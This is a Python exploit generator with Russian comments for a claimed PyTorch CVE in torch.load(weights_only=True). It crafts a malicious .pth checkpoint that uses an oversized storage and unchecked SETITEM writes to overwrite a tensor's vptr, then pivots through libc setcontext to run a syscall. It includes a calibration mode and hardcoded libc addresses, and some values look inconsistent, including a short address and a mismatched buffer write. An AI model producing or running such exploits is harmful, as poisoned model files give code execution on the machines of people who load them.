#!/usr/bin/env python3
"""
CVE-2026-24747 — генератор вредоносного .pth для torch.load(weights_only=True).
Тестировалось: torch 2.9.1+cpu, Python 3.12, Ubuntu x86-64, ASLR off.

Два вектора уязвимости (оба закрыты в torch >= 2.10):
  ВЕКТОР 1 — storage size mismatch:
    pickle заявляет numel = 2^24 элементов float64 (128 МБ логической памяти),
    а запись data/0 в zip-архиве физически содержит PHYS_BYTES байт (8 КБ).
    c10::Storage аллоцируется по факту, но тензор "видит" 128 МБ =>
    любые tensor[k] при k < 2^24 читают/пишут за пределами буфера.
    Патч: TORCH_CHECK(size == numel*elementSize) в torch/csrc/jit/python/init.cpp.

  ВЕКТОР 2 — SETITEM по не-dict:
    weights_only-unpickler до патча не валидировал тип stack[-1] для SETITEM.
    tensor[k] = double => OOB-запись 8 байт с полностью контролируемым
    значением (биты double кладём бит-в-бит) по адресу dp + 8k.
    Патч: _check_set_item_target() в torch/_weights_only_unpickler.py.

Схема пейлоада (обход NX — куча rw-p, не исполняется):
  * тензор A ("писатель") и тензор B ("цель") смотрят на один storage;
  * ВСЕ SETITEM выполняются через A (его метаданные не задеваются записями),
    слоты k подобраны так, что записи ложатся в impl B:
      slot+13..slot+56 — поля ucontext (реплики структуры для setcontext):
        +0x68 rdi=SYS_open, +0x70 rsi=путь, +0x88 rdx=флаги, +0x98 rcx=mode,
        +0xA0 rsp=пивот-стек, +0xA8 rip=libc.syscall, +0xE0 fpregs, +0x1C0 mxcsr
      slot+0 (ПОСЛЕДНЯЯ запись) — vptr тензора B;
  * из pickle возвращается B; деструктор B — виртуальный вызов по
    подменённому vptr => fake vtable (всё data/0[0x80..0x1000) = setcontext);
  * setcontext: `push rdi; ... pop rdx` превращает rdx в this=impl B,
    грузит регистры из записанных нами полей, пивотит стек на data/0 и
    прыгает на libc.syscall => open("/tmp/pwned", O_CREAT|O_WRONLY, 0666),
    затем ret => libc._exit. Исполняется только r-x код libc.

Режимы:
  mark    — безопасная калибровка: 10 SETITEM с малыми значениями ВНУТРИ
            8КБ буфера (никаких OOB). Служит для замера фактических dp/impl
            на таргете. Длина data.pkl байт-в-байт равна fight (см. ниже).
  fight   — боевой файл: 9 SETITEM ucontext-полей + SETITEM vptr (последней).

Побайтовый паритет mark/fight (условие переносимости калибровки):
  BININT — всегда 5 байт, BINFLOAT — всегда 9 байт при любых значениях,
  число SETITEM — 10 в обоих режимах => аллокации C++ идентичны.

Вариативность адресов libc снята требованием запуска жертвы под
PYTHONHASHSEED=0 и setarch -R (ASLR off) одним и тем же способом (tty, без пайпа).
"""
import argparse
import io
import struct
import zipfile

import torch

N_ELEMENTS = 1 << 24  # заявленный numel (2^24 float64 = 128 МБ логически)
PHYS_BYTES = 8192  # фактический размер записи data/0 (вектор 1)
VT_OFF = 0x80  # fake vtable внутри data/0 (dp + VT_OFF)
FPREGS_OFF = 0x1000  # буфер fldenv (валидный FPU control word)
STACK_OFF = 0x1A00  # пивот-стек: [ret после libc.syscall] = libc._exit
PATH_OFF = 0x1F00  # строка "/tmp/pwned\0"


def binfloat_bits(q: int) -> bytes:
    """BINFLOAT-опкод с double, чьи 8 байт бит-в-бит равны q (всегда 9 байт)."""
    return b"\x47" + struct.pack(">d", struct.unpack("<d", struct.pack("<Q", q))[0])


def srs(s: str) -> bytes:
    """SHORT_BINUNICODE-опкод со строкой."""
    return b"U" + bytes([len(s)]) + s.encode()


def rebuild_tensor() -> bytes:
    """Серия опкодов: '_rebuild_tensor_v2(storage, 0, (N,), (1,), False, None, None)'."""
    return (
        b"c"
        + b"torch._utils\n_rebuild_tensor_v2\n"  # GLOBAL
        + b"("
        + b"\x68\x01"  # MARK + BINGET 1 (storage)
        + b"J"
        + struct.pack("<i", 0)  # BININT: storage_offset=0
        + b"J"
        + struct.pack("<i", N_ELEMENTS)
        + b"\x85"  # size=(N,)
        + b"J"
        + struct.pack("<i", 1)
        + b"\x85"  # stride=(1,)
        + b"\x89"  # NEWFALSE: requires_grad
        + b"N"
        + b"N"  # None, None
        + b"t"
        + b"R"
    )  # TUPLE + REDUCE


def build_data_pkl(mode: str, slot: int, dp: int, syms: dict) -> bytes:
    """
    Собирает data.pkl (pickle protocol 2) вручную.

    Структура (роли разделены — писатель A не равен цели B):
      storage #0 (numel=2^24, вектор 1)  -> memo[1]
      тензор A ("писатель")              -> memo[2]
      тензор B ("цель")                  -> memo[3]
      BINGET 2  (A наверх стека: stack[-1] для SETITEM)
      10 x SETITEM через A по слотам цели B (vptr — ПОСЛЕДНЕЙ записью)
      BINGET 3  (B наверх: из load вернётся именно B)
      STOP
    """
    p = bytearray(b"\x80\x02")  # PROTO 2

    # --- storage #0 с несогласованным numel (ВЕКТОР 1) ---
    p += b"(" + srs("storage") + b"c" + b"torch\nDoubleStorage\n"
    p += srs("0") + srs("cpu") + b"J" + struct.pack("<i", N_ELEMENTS)
    p += b"t" + b"Q"  # TUPLE + BINPERSID
    p += b"q\x01"  # BINPUT 1 = storage

    # --- два тензора над одним storage ---
    p += rebuild_tensor()
    p += b"q\x02"  # BINPUT 2: A (писатель)
    p += rebuild_tensor()
    p += b"q\x03"  # BINPUT 3: B (цель)

    p += b"\x68\x02"  # BINGET 2: писатель A наверх

    if mode == "mark":
        # калибровка: 10 записей, слоты 100..1000 — внутри data/0, безопасно;
        # длина и число записей совпадают с fight => раскладка кучи идентична
        for s in range(100, 1100, 100):
            p += b"J" + struct.pack("<i", s) + binfloat_bits(0x3FF0000000000000) + b"s"
    else:
        # бой: 9 полей ucontext (смещения внутри impl B) + vptr ПОСЛЕДНЕЙ.
        # rdx при vcall = impl B (this), поэтому rdi=rdx+0x68, ..., rip=rdx+0xA8.
        writes = [
            (13, 2),  # impl+0x68: rdi  = SYS_open (2)
            (14, dp + PATH_OFF),  # impl+0x70: rsi  = "/tmp/pwned"
            (17, 0x41),  # impl+0x88: rdx  = O_CREAT|O_WRONLY
            (18, 2),  # impl+0x90: rax  (страховка)
            (19, 438),  # impl+0x98: rcx  = 0666 (переложится в rdx)
            (20, dp + STACK_OFF),  # impl+0xA0: rsp  = пивот-стек в data/0
            (21, syms["syscall"]),  # impl+0xA8: rip  = libc.syscall
            (28, dp + FPREGS_OFF),  # impl+0xE0: fpregs (fldenv читает CW=0x037F)
            (56, 0x1F80),  # impl+0x1C0: mxcsr (валидное значение)
        ]
        for d, v in writes:
            p += b"J" + struct.pack("<i", slot + d) + binfloat_bits(v) + b"s"
        # vptr — ПОСЛЕДНЯЯ запись: до неё тензор B ещё полностью валиден
        p += b"J" + struct.pack("<i", slot) + binfloat_bits(dp + VT_OFF) + b"s"

    p += b"\x68\x03"  # BINGET 3: цель B наверх
    p += b"."  # STOP -> из load вернётся B
    return bytes(p)


def make_data0(dp: int, setctx: int, syms: dict) -> bytes:
    """data/0 (фактические байты недо-выделенного storage) для fight-режима."""
    buf = bytearray(PHYS_BYTES)
    # вся fake vtable — один вход: setcontext (обход NX: кучу не исполняем)
    for i in range(VT_OFF, FPREGS_OFF, 8):
        struct.pack_into("<Q", buf, i, setctx)
    # буфер fldenv: FPU control word 0x037F — все FPU-исключения замаскированы
    struct.pack_into("<H", buf, FPREGS_OFF, 0x037F)
    # пивот-стек: после ret из libc.syscall управление уходит на libc._exit
    struct.pack_into("<Q", buf, STACK_OFF, syms["_exit"])
    # строка пути для open()
    buf[PATH_OFF : PATH_OFF + 10] = b"/tmp/pwned\x00"
    return bytes(buf)


def assemble(out: str, data0: bytes, data_pkl: bytes) -> None:
    """Собирает валидный zip-архив checkpoint'а (каркас — от эталонного torch.save)."""
    tmp = io.BytesIO()
    torch.save(torch.zeros(1), tmp)  # эталонная структура архива
    with zipfile.ZipFile(io.BytesIO(tmp.getvalue())) as zf:
        infos = zf.infolist()
        records = {i.filename: zf.read(i.filename) for i in infos}
    prefix = next(n.split("data.pkl")[0] for n in records if n.endswith("data.pkl"))
    records[prefix + "data/0"] = data0
    records[prefix + "data.pkl"] = data_pkl
    with zipfile.ZipFile(out, "w", zipfile.ZIP_STORED) as zo:
        for info in infos:
            zo.writestr(info, records[info.filename])


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="CVE-2026-24747 exploit generator")
    ap.add_argument("--out", default="evil.pth")
    ap.add_argument(
        "--mode", choices=["mark", "fight"], default="mark", help="mark — безопасная калибровка; fight — боевой файл"
    )
    ap.add_argument(
        "--dp", type=lambda s: int(s, 0), default=0, help="dp тензора из калибровки (data_ptr) — только для fight"
    )
    ap.add_argument("--slot", type=int, default=0, help="SLOT = (implB - dp)//8 из калибровки — только для fight")
    ap.add_argument(
        "--setctx", type=lambda s: int(s, 0), default=0x7FFFF7CAF20, help="адрес libc setcontext (ASLR off)"
    )
    ap.add_argument("--syscall", type=lambda s: int(s, 0), default=0x7FFFF7D6B720, help="адрес libc syscall (ASLR off)")
    ap.add_argument("--exit", type=lambda s: int(s, 0), default=0x7FFFF7D36110, help="адрес libc _exit (ASLR off)")
    a = ap.parse_args()

    if a.mode == "mark":
        assemble(a.out, bytes(PHYS_BYTES), build_data_pkl("mark", 0, 0, None))  # data/0 нулевой
    else:
        syms = {"syscall": a.syscall, "_exit": a.exit}
        assemble(a.out, make_data0(a.dp, a.setctx, syms), build_data_pkl("fight", a.slot, a.dp, syms))
    print(f"[+] {a.out} mode={a.mode}" + (f" dp={a.dp:#x} slot={a.slot}" if a.mode == "fight" else ""))
